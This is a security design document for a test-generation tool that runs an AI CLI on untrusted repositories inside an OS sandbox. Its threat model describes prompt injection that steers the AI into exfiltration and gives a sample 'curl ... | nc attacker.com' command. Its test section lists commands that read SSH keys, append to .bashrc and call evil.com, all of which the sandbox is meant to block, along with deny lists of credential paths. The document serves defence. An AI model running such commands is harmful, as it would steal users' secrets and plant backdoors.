# 🔒 Security Architecture

## Overview

**TS Coverage Improver** implements **maximum security sandboxing** to protect against malicious code in analyzed repositories using **Anthropic Sandbox Runtime**.

This document describes our security architecture, threat model, and defense mechanisms.

**Related Documentation:**
- **Production Token Management:** See [`PRODUCTION_TOKEN_MANAGEMENT.md`](./PRODUCTION_TOKEN_MANAGEMENT.md) for enterprise-grade secrets management strategy
- **Sandbox Implementation:** See [`SANDBOX_IMPLEMENTATION.md`](./SANDBOX_IMPLEMENTATION.md) for detailed sandboxing architecture

---

## 🎯 Threat Model

### Attack Vectors We Defend Against

#### 1. **Malicious Repository Code**
- Pre-commit hooks that execute arbitrary code
- Hidden scripts in `.git/hooks/`
- Malicious npm package.json scripts
- Binary executables disguised as source files

#### 2. **Prompt Injection Attacks**
- AI tricked into running data exfiltration commands
- Commands like `curl ~/.ssh/id_rsa | nc attacker.com 1234`
- AI executing destructive operations (`rm -rf`)
- Writing backdoors to system configuration files

#### 3. **Data Exfiltration**
- Reading SSH private keys (`~/.ssh/id_rsa`)
- Accessing AWS credentials (`~/.aws/credentials`)
- Stealing GitHub tokens from `.gitconfig`
- Reading Docker configs or other secrets

#### 4. **Lateral Movement**
- Writing to other repositories on disk
- Modifying system files
- Creating persistent backdoors (`.bashrc`, `.zshrc`)
- Accessing Docker socket for container escape

---

## 🏗️ Defense Architecture

### Three-Layer Security Model

```
┌─────────────────────────────────────────────────────────────┐
│ Layer 1: Test Execution (Coverage Analysis)                │
│ - Basic process isolation (minimal env vars)               │
│ - No tokens in environment                                 │
│ - Timeout enforcement (SIGTERM → SIGKILL)                  │
│ - User isolation (uid/gid on Unix)                         │
│ - NOTE: Sandbox disabled (network proxy blocks npm)        │
└─────────────────────────────────────────────────────────────┘
                            ▼
┌─────────────────────────────────────────────────────────────┐
│ Layer 2: AI Execution (Test Generation) - SANDBOXED        │
│ - OS-Level Sandboxing (Anthropic Runtime)                  │
│ - Filesystem restrictions (deny ~/.ssh, allow workspace)   │
│ - Network filtering (allow only Anthropic API + GitHub)    │
│ - Unix socket blocking (prevent Docker escape)             │
│ - Mandatory deny paths (shell configs, git hooks)          │
└─────────────────────────────────────────────────────────────┘
                            ▼
┌─────────────────────────────────────────────────────────────┐
│ Layer 3: Git Operations (PR Creation)                      │
│ - Isolated temp directories per job (UUID-based)           │
│ - Token in memory only (never written to disk)             │
│ - Automatic cleanup after completion                       │
└─────────────────────────────────────────────────────────────┘
```

---

## 🛡️ Security Features

### 1. Filesystem Isolation

#### **Read Restrictions (Deny-only pattern)**

By default, reads are allowed everywhere **except**:

- **SSH Keys:** `~/.ssh/*`
- **AWS Credentials:** `~/.aws/*`
- **Cloud Provider Configs:** `~/.config/gcloud`, `~/.azure`
- **Docker Config:** `~/.docker/*`
- **Sensitive Configs:** `~/.netrc`, `~/.npmrc`, `~/.gitconfig`
- **System Files:** `/etc/passwd`, `/etc/shadow`

#### **Write Restrictions (Allow-only pattern)**

By default, writes are **denied everywhere** except:

- Job-specific workspace directory (e.g., `/tmp/kraken-workspace-abc123`)
- System temp directories (`/tmp`, `/var/tmp`)

#### **Mandatory Deny Paths (Always blocked)**

Even within allowed directories, these paths are blocked:

- **Shell Configs:** `.bashrc`, `.zshrc`, `.bash_profile`, `.profile`
- **Git Hooks:** `.git/hooks/*`, `.git/config`
- **IDE Configs:** `.vscode/*`, `.idea/*`
- **CI/CD Configs:** `.github/workflows/*`, `.gitlab-ci.yml`
- **Package Files:** `package.json` (prevents npm script injection)
- **Environment Files:** `.env`, `.env.*`

### 2. Network Isolation

#### **Allow-only pattern**

By default, **all network access is denied** except:

- **Anthropic API:** `api.anthropic.com`, `*.anthropic.com`
- **GitHub API:** `github.com`, `*.github.com`, `api.github.com`
- **npm Registry:** `registry.npmjs.org`, `*.npmjs.org`

#### **Additional Restrictions**

- **No local port binding:** Prevents processes from starting HTTP servers
- **No Unix sockets:** Blocks access to Docker socket (`/var/run/docker.sock`)

### 3. Real-time Violation Monitoring

#### **macOS (Full Support)**

Uses `SandboxViolationStore` to tap into macOS system sandbox violation logs:

```bash
# View violations in real-time
log stream --predicate 'process == "sandbox-exec"' --style syslog
```

#### **Linux (Limited Support)**

Use `strace` for manual violation detection:

```bash
# Trace blocked operations
strace -f srt <command> 2>&1 | grep EPERM
```

### 4. Automatic Threat Response

When a **critical violation** is detected:

1. ✅ **Violation logged** to database with full context
2. ✅ **Job immediately terminated** (SIGTERM → SIGKILL)
3. ✅ **Job status updated** to FAILED with security reason
4. ✅ **Audit trail created** for compliance/forensics
5. ⚠️ **Alert sent** (TODO: Email/Slack integration)

#### Critical Violations

Auto-termination triggers on:

- Attempts to access `~/.ssh` (SSH keys)
- Attempts to access `~/.aws` (AWS credentials)
- Attempts to access `/etc/passwd` or `/etc/shadow`
- Network connections to unauthorized domains
- Any violation with severity = `critical`

---

## 📊 Security Profiles

Configure via `SANDBOX_PROFILE` environment variable:

### **Maximum Security (Default)**

```typescript
SANDBOX_ENABLED=true
SANDBOX_PROFILE=maximum
```

- ✅ Blocks all sensitive filesystem paths
- ✅ Network access to API endpoints only
- ✅ No Unix sockets
- ✅ No local port binding
- ✅ Full violation monitoring
- ✅ Auto-termination enabled

**Recommended for:** Production, untrusted repositories

### **Standard Security**

```typescript
SANDBOX_ENABLED=true
SANDBOX_PROFILE=standard
```

- ✅ Blocks SSH keys and AWS credentials
- ✅ Allows localhost network access
- ✅ Allows local port binding (for dev servers)
- ⚠️ Reduced violation monitoring

**Recommended for:** Development, testing with trusted repos

### **Minimal Security**

```typescript
SANDBOX_ENABLED=true
SANDBOX_PROFILE=minimal
```

- ⚠️ Minimal restrictions
- ⚠️ Allows most operations
- ⚠️ For testing only

**Recommended for:** Local development only, DO NOT use in production

### **Disabled (Not Recommended)**

```typescript
SANDBOX_ENABLED=false
```

- ❌ No OS-level sandboxing
- ❌ Basic process isolation only
- ❌ **INSECURE - DO NOT USE WITH UNTRUSTED REPOSITORIES**

---

## 🚀 Setup & Installation

### Dependencies

#### **macOS**

```bash
# Install ripgrep (required for deny path detection)
brew install ripgrep
```

#### **Linux**

```bash
# Ubuntu/Debian
apt-get install bubblewrap socat ripgrep

# Fedora
dnf install bubblewrap socat ripgrep

# Arch
pacman -S bubblewrap socat ripgrep
```

#### **Windows**

⚠️ Not currently supported

### Configuration

1. **Copy environment template:**

```bash
cp packages/backend/.env.example packages/backend/.env
```

2. **Enable sandbox:**

```env
SANDBOX_ENABLED=true
SANDBOX_PROFILE=maximum
SANDBOX_LOG_VIOLATIONS=true
SANDBOX_AUTO_TERMINATE_ON_CRITICAL=true
```

3. **Start application:**

```bash
cd packages/backend
pnpm start
```

You should see:

```
✅ Sandbox Runtime initialized successfully with maximum security
   - Network: 8 allowed domains
   - Filesystem: 13 denied read paths
   - Filesystem: 2 allowed write paths
```

---

## 🔍 Monitoring & Audit

### View Security Violations

#### **Database Query**

```bash
sqlite3 packages/backend/database.sqlite
```

```sql
-- View all violations
SELECT * FROM security_violations ORDER BY timestamp DESC LIMIT 10;

-- View critical violations
SELECT * FROM security_violations WHERE severity = 'critical';

-- View violations by job
SELECT * FROM security_violations WHERE jobId = 'job-id-here';
```

#### **API Endpoint (TODO)**

```bash
GET /api/security/violations
GET /api/security/violations/:jobId
GET /api/security/statistics
```

### View System Violations (macOS only)

```bash
# Real-time monitoring
log stream --predicate 'process == "sandbox-exec"' --style syslog

# Recent violations
log show --predicate 'process == "sandbox-exec"' --last 1h
```

---

## 🧪 Security Testing

### Test Filesystem Protection

```bash
# Should BLOCK (denied read)
srt "cat ~/.ssh/id_rsa"
srt "cat ~/.aws/credentials"

# Should BLOCK (denied write)
srt "echo 'malicious' >> ~/.bashrc"
srt "echo 'evil' > .git/hooks/pre-commit"

# Should ALLOW (workspace write)
cd /tmp/test-workspace
srt "echo 'test' > test.txt"
```

### Test Network Protection

```bash
# Should ALLOW
srt "curl https://api.anthropic.com"
srt "curl https://api.github.com"

# Should BLOCK
srt "curl https://evil.com/exfiltrate"
srt "curl http://example.com"
```

### Test Violation Monitoring

Run a job and intentionally trigger violations to ensure they're logged.

---

## ⚠️ Known Limitations

### 1. **Test Execution Not Sandboxed**

**Current State:**
- Test execution (npm install, jest) uses basic process isolation only
- Sandbox is disabled because network proxy blocks npm registry access

**Security Mitigations:**
- ✅ No tokens in environment variables
- ✅ Minimal env vars (PATH, HOME, NODE_ENV only)
- ✅ Timeout enforcement
- ✅ User isolation on Unix

**Risk Assessment:**
- **Medium risk:** Malicious package.json scripts could execute arbitrary code
- **Mitigation:** Test execution doesn't have access to sensitive tokens
- **Production:** Consider Docker containers for stronger test isolation

### 2. **Not a Silver Bullet**

- Can be bypassed with kernel exploits
- Zero-day vulnerabilities in `sandbox-exec` or `bubblewrap`
- Social engineering attacks on developers

### 3. **Performance Impact**

- ~50-100ms overhead per sandboxed operation
- Network proxy adds latency (currently disabled for test execution)

### 4. **Platform Dependencies**

- macOS: Requires `ripgrep`
- Linux: Requires `bubblewrap + socat + ripgrep`
- Windows: Not supported

### 5. **Edge Cases**

- **Symlink attacks:** Mitigated by deny paths but not foolproof
- **TOCTOU races:** Time-of-check-time-of-use vulnerabilities possible
- **Resource exhaustion:** No CPU/memory limits (use cgroups separately)

### 6. **Linux Mandatory Deny Paths**

On Linux, mandatory deny paths only block **existing files** due to bubblewrap's bind-mount approach. macOS uses glob patterns which block both existing and new files.

---

## 🔑 Token Management

### Current Approach (Assessment)

Tokens are managed simply for this take-home assessment:

**System Tokens:**
- `ANTHROPIC_API_KEY` - Environment variable, read on startup
- `GITHUB_TOKEN` - Provided via API request, kept in memory only during job execution

**Token Lifecycle:**
1. User submits job with GitHub token
2. Token stored in memory (JobQueueService)
3. Token written to `.env` file in isolated workspace for AI CLI execution
4. AI CLI reads token from `.env` file
5. Token cleaned up when job completes (workspace deleted)

**Security Characteristics:**
- ✅ Test execution is secure (no tokens in env vars)
- ✅ Git operations secure (token in memory only, never persisted)
- ⚠️ AI execution has theoretical vulnerability (token in `.env` file could be read by malicious repo code)
- ✅ Mitigated by sandbox network filtering (even if read, can't exfiltrate)

### Production Recommendation

For enterprise deployment, implement multi-layer token management:

**1. System Secrets (AWS Secrets Manager / GCP Secret Manager)**
- Store `ANTHROPIC_API_KEY`, `GITHUB_APP_PRIVATE_KEY`, `DB_ENCRYPTION_KEY`
- Automatic rotation every 90 days
- IAM-based access control
- Full audit logging

**2. User Authentication (GitHub App vs PAT)**
- **Primary:** GitHub App with installation tokens (1hr expiry, auto-refresh)
- **Fallback:** Encrypted Personal Access Tokens in database (AES-256-GCM)
- Store installation IDs (not sensitive) vs encrypted tokens

**3. Token Lifecycle**
- Scheduled rotation jobs (cron)
- Automatic cleanup of inactive tokens (90+ days)
- Cache secrets in memory (5-minute TTL)
- Never log sensitive values

**4. AI Execution Security**
Instead of writing token to `.env` file:
```typescript
// Pass token directly to sandboxed process
const result = await enhancedSandbox.execute(command, {
  env: {
    ANTHROPIC_API_KEY: await secretsService.getAnthropicKey(),
    // Don't persist to disk
  },
});
```

**Benefits:**
- Short-lived tokens (1hr vs unlimited)
- Centralized revocation
- Automatic rotation
- Full audit trail
- No tokens on disk

**Implementation Effort:** ~3-4 weeks
**Cost:** ~$5-10/month (Secrets Manager + GitHub App)

---

## 📚 Further Reading

- [Anthropic Sandbox Runtime Documentation](https://github.com/anthropic-experimental/sandbox-runtime)
- [Claude Code Sandboxing](https://docs.claude.com/en/docs/claude-code/sandboxing)
- [Beyond Permission Prompts](https://www.anthropic.com/engineering/claude-code-sandboxing)
- [macOS Seatbelt Guide](https://reverse.put.as/wp-content/uploads/2011/09/Apple-Sandbox-Guide-v1.0.pdf)
- [Bubblewrap Documentation](https://github.com/containers/bubblewrap)

---

## 🆘 Incident Response

### If a Security Violation Occurs

1. **Check severity** in `security_violations` table
2. **Review violation details** (path, operation, metadata)
3. **Analyze job context** (repository, file being analyzed)
4. **Review audit log** for related violations
5. **Block repository** if malicious activity confirmed
6. **Update deny paths** if new attack vector discovered

### If a Critical Violation Occurs

1. Job is **auto-terminated** immediately
2. Check database for violation details
3. Investigate repository for malicious code
4. Report to repository owner if applicable
5. Consider adding to malicious domain/repo blocklist

---

## 🔐 Best Practices

1. ✅ **Always enable sandbox** in production
2. ✅ **Use maximum security profile** for untrusted repos
3. ✅ **Monitor violations regularly**
4. ✅ **Keep sandbox runtime updated**
5. ✅ **Review audit logs** for suspicious patterns
6. ✅ **Test with malicious repos** periodically
7. ⚠️ **Never disable sandbox** for untrusted code
8. ⚠️ **Review violation statistics** weekly

---

## 📞 Security Contacts

**Report security vulnerabilities:**
- Create a GitHub Security Advisory
- Email: security@example.com (TODO: Update)

**Security Team:**
- TODO: Add team contacts

---

**Last Updated:** December 2024
**Version:** 1.0.0
